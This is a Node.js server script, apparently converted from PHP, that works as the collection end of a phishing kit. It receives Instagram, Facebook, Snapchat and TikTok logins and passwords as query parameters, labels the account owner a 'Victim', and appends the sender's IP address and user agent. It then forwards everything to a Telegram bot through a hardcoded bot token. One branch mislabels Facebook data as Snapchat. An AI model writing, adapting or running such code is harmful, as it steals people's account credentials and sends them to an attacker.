const http = require('http');
const https = require('https');
const url = require('url');

const botToken = "9126912201:AAFX4g0NHoqVDs-xasvy7z5if6V-KWwg8ZM";

const server = http.createServer(async (req, res) => {
    res.setHeader('Content-Type', 'application/json');

    const parsedUrl = url.parse(req.url, true);
    const query = parsedUrl.query;

    if (req.method === 'GET' && query.method) {
        const method = query.method;
        const ipAddress = req.socket.remoteAddress;
        const userAgent = req.headers['user-agent'] || '';

        let message = '';
        let chatID = query.id;
        let isValid = false;

        if (method === 'insta' && query.username && query.email && query.pass && query.id) {
            isValid = true;
            message = `<b>New Instagram Account Data</b>\n\n<b>🙂 Victim Username :</b> ${query.username} \n\n<b>🔆 Email/Number :</b> <code>${query.email}</code> \n<b>📛 Password :</b> <code>${query.pass}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n\n<b>UserAgent :</b> ${userAgent}`;
        } else if (method === 'facebook' && query.email && query.password && query.id) {
            isValid = true;
            message = `<b>New Snapchat Account Details</b>\n\n<b>🔆 Email :</b> <code>${query.email}</code>\n<b>📛 Password :</b> <code>${query.password}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;
        } else if (method === 'snapchat' && query.logmail && query.logpass && query.id) {
            isValid = true;
            message = `<b>New Snapchat Account Data</b>\n\n<b>🔆 Email :</b> <code>${query.logmail}</code>\n<b>📛 Password :</b> <code>${query.logpass}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;
        } else if (method === 'Tiktok' && query.email && query.password) {
            isValid = true;
            chatID = "7336312975";
            // Note: The original PHP code references undefined variables $logmail and $logpass here, 
            // which are mapped to query.email and query.password respectively to maintain logic.
            message = `<b>New TikTok Data</b>\n\n<b>🔆 Email :</b> <code>${query.email}</code>\n<b>📛 Password :</b> <code>${query.password}</code>\n\n<b>User IP Address :</b> ${ipAddress} \n<b>UserAgent :</b> ${userAgent}`;
        }

        if (isValid) {
            const data = new URLSearchParams({
                chat_id: chatID,
                text: message,
                parse_mode: 'HTML'
            });

            try {
                const telegramUrl = `https://api.telegram.org/bot${botToken}/sendMessage?${data.toString()}`;
                const response = await fetch(telegramUrl);
                
                if (response.ok) {
                    res.end(JSON.stringify({ success: true }));
                } else {
                    res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
                }
            } catch (error) {
                res.end(JSON.stringify({ success: false, message: 'Failed to send the message' }));
            }
        } else {
            res.end(JSON.stringify({ success: false, message: 'Invalid method or missing parameters' }));
        }
    } else {
        res.end(JSON.stringify({ success: false, message: 'Request method not supported or no method specified' }));
    }
});

const PORT = process.env.PORT || 3000;
server.listen(PORT, () => {
    console.log(`Server is running on port ${PORT}`);
});
